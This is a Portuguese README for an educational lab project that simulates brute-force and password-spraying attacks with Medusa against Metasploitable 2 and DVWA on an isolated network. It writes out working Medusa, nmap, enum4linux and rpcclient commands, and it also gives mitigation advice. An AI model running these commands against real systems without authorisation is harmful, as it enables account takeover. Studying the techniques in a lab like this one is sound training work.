# projeto-bruteforce-dio

 Ataques de Força Bruta com Medusa em Ambiente Controlado
Projeto prático desenvolvido para o desafio de código da Digital Innovation One (DIO) , com o objetivo de simular ataques de força bruta (FTP, formulário web DVWA e SMB) em um ambiente de laboratório totalmente isolado, utilizando Kali Linux e a ferramenta Medusa , contra os ambientes intencionalmente vulneráveis ​​Metasploitable 2 e DVWA .

⚠️ Aviso de uso ético (Isenção de responsabilidade)

Todo o conteúdo deste repositório é exclusivamente educacional . Os testes foram realizados em uma rede interna isolada (host-only), sem qualquer conexão com a internet ou com sistemas de terceiros.

Nunca execute técnicas de força bruta contra sistemas que você não possua ou para os quais não tenha autorização explícita por escrito. O uso indevido dessas técnicas pode configurar o crime previsto na Lei nº 12.737/2012 (Lei Carolina Dieckmann) e na Lei nº 14.155/2021, além de legislações equivalentes em outros países.

🎯 Objetivo
Compreender na prática como funcionam ataques de força bruta (força bruta) e de sobrecarga de senhas (pulverização de senhas) contra serviços comuns em redes corporativas (FTP, aplicações web e SMB), utilizando o Medusa como ferramenta principal, e documentar:

os comandos usados ​​em cada cenário;
as listas de palavras criadas para os testes;
como evidências de acesso obtidas;
as medidas de mitigação recomendadas para cada vulnerabilidade explorada.
🧱 Arquitetura do Laboratório
Máquina	Função	Sistema	IP (exemplo)
Kali Linux	Máquina	Kali Linux 2024.x	192.168.56.10
Metasploitable 2	Alvo vulnerável (FTP, SMB, DVWA)	Ubuntu 8.04 (modificado)	192.168.56.20
Rede: VirtualBox Host-Only Adapter ( vboxnet0), garantindo que o tráfego de ataque fique restrito à rede interna do laboratório, sem saída para a internet ou para a rede do host.

┌───────────────────────┐        Rede Host-Only        ┌───────────────────────────┐
│     Kali Linux         │ <───── 192.168.56.0/24 ────> │     Metasploitable 2       │
│  192.168.56.10          │                              │  192.168.56.20             │
│  (Medusa, Nmap,          │                              │  FTP (vsftpd 2.3.4)        │
│   enum4linux)            │                              │  SMB (Samba 3.x)           │
│                           │                              │  DVWA (Apache/PHP/MySQL)   │
└───────────────────────┘                              └───────────────────────────┘
⚙️ Configuração do Ambiente
1. VirtualBox — Rede Host-Only
Arquivo > Host Network Manager → criar um adaptador (ex.: vboxnet0), com DHCP desabilitado para controle manual dos IPs.
Em cada VM: Configurações > Rede > Adaptador 1 → Habilitado, conectado a Adaptador Host-Only , selecionando vboxnet0.
Atribuir IPs estáticos dentro da mesma sub-rede:
Kali Linux:192.168.56.10/24
Metasploitable 2:192.168.56.20/24
2. Kali Linux
sudo apt update && sudo apt install -y medusa nmap enum4linux smbclient hydra
3. Metasploitable 2
Baixe a imagem oficial (SourceForge / repositório Rapid7) e importe no VirtualBox.
Login padrão: msfadmin/ msfadmin.
Validar que os serviços FTP (porta 21) e SMB (139/445) estão ativos:
sudo /etc/init.d/vsftpd status
sudo /etc/init.d/smbd status
4. DVWA (Aplicação Web Maldita e Vulnerável)
O Metasploitable 2 já inclui o DVWA em http://192.168.56.20/dvwa/. Após o login inicial ( admin/ password), vá em DVWA Security e defina o nível como Low , para focar no exercício de força bruta sem interferência de outras proteções (token CSRF, captcha etc.) nesta primeira etapa.

Opcional: repita o teste em nível Médio/Alto para comparar o efeito das mitigações.

🔍 Reconhecimento Inicial
Antes de qualquer tentativa de força bruta, foi feito um levantamento de portas e serviços com Nmap:

nmap -sV -p21,22,80,139,445 192.168.56.20
Saída resumida esperada:

21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1
80/tcp  open  http        Apache httpd 2.2.8
139/tcp open  netbios-ssn Samba smbd 3.X
445/tcp open  netbios-ssn Samba smbd 3.X
Um script de apoio para automatizar essa etapa está disponível em scripts/lab_recon.sh.

🔑 Cenário 1 — Força Bruta em FTP
Serviço: vsftpd 2.3.4 (porta 21) — versão conhecida por vulnerabilidades, usada aqui apenas como alvo de treino de autenticação.

Comando Medusa:

medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 \
       -f
Parâmetro	Significado
-h	Host alvo
-U	Lista de palavras de usuários
-P	Lista de senhas
-M ftp	» de ataque (FTP)
-t 4	4 fios paralelos
-f	Interrompa assim que encontrar a primeira credencial válida
Resultado obtido (exemplo):

ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
Validação do acesso:

ftp 192.168.56.20
Name: msfadmin
Password: msfadmin
ftp> ls
Login confirmado com sucesso, validando a credencial encontrada pela Medusa.

🌐 Cenário 2 — Automação de Ataque em Formulário Web (DVWA)
Alvo: formulário de login do DVWA ( http://192.168.56.20/dvwa/login.php), nível de segurança Baixo .

Passo 1 — Capturar a estrutura da requisição

Com o Burp Suite, DevTools do navegador ou curl -v, identificamos os campos do formulário POST, o cookie de sessão necessária ( PHPSESSID) e a mensagem de erro exibida em caso de falha ( Login failed).

Passo 2 — Comando Medusa (módulo web-form)

medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m DENY-SIGNAL:"Login failed" \
       -m FORM-DATA:"post?username=&password=&Login=Login" \
       -t 4
💡 Observação: o Medusa exige que o cookie de sessão ( PHPSESSID) e o token user_tokendo DVWA sejam tratados manualmente. Como o DVWA usa token CSRF no formulário de login, o ataque foi validado no nível Low (sem token dinâmico); A limitação observada ao tentar o mesmo contra o nível Médio/Alto também foi documentada.

Essa foi uma das principais lições práticas do cenário web: nem toda ferramenta de força bruta automaticamente contorna sozinha proteções de CSRF/token — é preciso tratamento de sessão adicional (ex.: scripts próprios ou Hydra com suporte a cookies dinâmicos).

Alternativa documentada — script Python

Como alternativa (e para estimular o aprendizado), foi documentado também um pequeno script Python usando requestse BeautifulSouppara extrair o user_tokendinâmico antes de cada tentativa — disponível em scripts/dvwa_bruteforce.py.

Resultado obtido (exemplo):

ACCOUNT FOUND: [web-form] Host: 192.168.56.20 User: admin Password: password [SUCCESS]
🧑‍💻 Cenário 3 — Pulverização de senha em SMB com Enumeração de Usuários
Diferente da força bruta tradicional (muitas senhas por usuário), o password spraying testa poucas senhas comuns contra muitos usuários, diminuindo o risco de bloqueio de conta por tentativas excessivas — uma técnica muito usada contra ambientes corporativos reais.

Passo 1 — Enumeração de usuários via SMB

enum4linux -U 192.168.56.20
ou, alternativamente:

smbclient -L //192.168.56.20 -N
rpcclient -U "" -N 192.168.56.20 -c "enumdomusers"
Essas ferramentas retornam uma lista de contas válidas no sistema (ex.: msfadmin, user, service, postgres), incorporada à wordlist wordlists/usuarios.txt.

Passo 2 — Spray de senha com Medusa

medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas_spray.txt \
       -M smbnt \
       -t 2 \
       -f
wordlists/senhas_spray.txtcontém poucas senhas muito comuns (ex.: 123456, password, msfadmin), simulando o comportamento real de um atacante que evita lockouts.

Resultado obtido (exemplo):

ACCOUNT FOUND: [smbnt] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
Validação do acesso:

smbclient //192.168.56.20/tmp -U msfadmin%msfadmin
📂 Listas de palavras utilizadas
As listas de palavras usadas neste laboratório são propositalmente simples, refletindo o tipo de erro humano mais comum (senhas falhas, padrão ou reaproveitadas) — exatamente o que esses ataques exploram na prática:

wordlists/usuarios.txt— usuários comuns/padrão do Metasploitable 2 + nomes obtidos via enumeração SMB.
wordlists/senhas.txt— senhas fracas/comuns usadas em cenários de FTP e DVWA.
wordlists/senhas_spray.txt— subconjunto limitado de senhas muito comum, usado especificamente em cenários de pulverização de senhas.
Para cenários reais de auditoria (sempre com autorização), listas maiores como rockyou.txt(incluídas no Kali em /usr/share/wordlists/) costumam ser utilizadas — aqui optei por listas enxutas para manter o foco didático e tempos de execução curtos.

✅ Resultados e Validação de Acessos
Cenário	Serviço	Usuário	Senha	Status	Validação
1	FTP	msfadmin	msfadmin	✅ Sucesso	Manual de login viaftp
2	DVWA (formulário web)	admin	password	✅ Sucesso	Login manual sem navegador
3	SMB	msfadmin	msfadmin	✅ Sucesso	Manual de login viasmbclient
Capturas de tela de cada etapa estão disponíveis na pasta /images.

🛡️ Recomendações de Mitigação
Vulnerabilidade explorada	Recomendação de mitigação
Senhas fracas/padrão em FTP	Desabilitar contas padrão, aplicar política de senha forte (tamanho mínimo, complexidade, rotação) e preferir SFTP/FTPS com autenticação por chave em vez de FTP puro.
Ausência de limite de esforço no login web (DVWA)	Implementar limitação de taxa, bloqueio temporário de conta após N tentativas de falhas, CAPTCHA, autenticação multifator (MFA) e tokens CSRF válidos e renovados a cada requisição.
Exposição de usuários via enumeração SMB ( enum4linux/ rpcclient)	Restringir sessões nulas no Samba ( restrict anonymous), desabilitar SMBv1, segmentar a rede e aplicar firewall entre hosts.
Ataque de força bruta com senhas	Política de senha com bloqueio progressivo (account lockout), monitoramento de tentativa de login com SIEM/IDS, MFA e banimento de senhas presentes em listas desconhecidas de vazamentos (ex.: API Have I Been Pwned).
Falta de monitoramento	Logging centralizado e alertas para diversas tentativas de detecção de falhas em curto intervalo de tempo (ex.: Fail2Ban, SIEM).
🧠 Aprendizados e Reflexões
Ataques de força bruta são simples de executar, mas sua eficácia real depende quase da higiene de senhas do ambiente-alvo — a maior parte das credenciais do Metasploitable 2 foi obtida por ser literalmente o nome de usuário repetido como senha.
O cenário web (DVWA) deixou claro que ferramentas de automação de força bruta não lidam sozinhas com proteções modernas (token CSRF,sessão dinâmica, CAPTCHA) — é necessário entender o fluxo da aplicação para adaptar o ataque, o que também evidencia o valor dessas proteções como mitigação.
A técnica de pulverização de senha reforça a importância de políticas de bloqueio inteligentes: um bloqueio após algumas tentativas por usuário é menos eficaz contra a pulverização do que um monitoramento baseado em volume de experimentos por IP/origem.
Trabalhar em uma rede host-only isolada foi essencial para garantir que todo o exercício fique contido, sem qualquer risco de impacto em sistemas reais.
🗂️ Estrutura do Repositório
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── senhas_spray.txt
├── scripts/
│   ├── lab_recon.sh
│   └── dvwa_bruteforce.py
└── images/
    ├── 01-topologia-rede.png
    ├── 02-nmap-scan.png
    ├── 03-medusa-ftp.png
    ├── 04-dvwa-login.png
    └── 05-medusa-smb.png
📚 Referências
Kali Linux — Site Oficial
Medusa — Documentação Oficial
DVWA — Damn Vulnerable Web Application
Nmap — Manual Oficial
Metasploitable 2 — Rapid7
OWASP — Prevenção de ataques de preenchimento de credenciais e força bruta
Slide da DIO: Criando um Ataque Brute Force de senhas com Medusa e Kali Linux
